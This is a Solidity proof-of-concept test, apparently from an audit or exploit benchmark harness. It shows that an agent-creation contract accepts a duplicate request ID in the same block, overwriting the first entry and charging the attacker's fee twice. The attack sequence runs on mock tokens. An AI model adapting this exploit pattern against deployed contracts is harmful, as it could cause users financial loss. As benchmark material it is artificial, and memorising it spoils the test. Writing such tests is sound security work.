// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xA77AC);
        _attacker(attacker);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(attacker, 300e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("same-block-identical-request");
        string memory proposal = "base64-proposal";
        string memory url = "https://example.com";

        vm.prank(attacker);
        blueprint.createAgentWithToken(pid, proposal, address(0), url, address(mockToken));

        bool secondSucceeded;
        vm.prank(attacker);
        try blueprint.createAgentWithToken(pid, proposal, address(0), url, address(mockToken)) returns (bytes32) {
            secondSucceeded = true;
        } catch {
            secondSucceeded = false;
        }

        assertTrue(secondSucceeded, "identical second request reverted instead of overwriting");
        assertEq(mockToken.balanceOf(attacker), 100e18, "fees were not charged twice");
    }
}
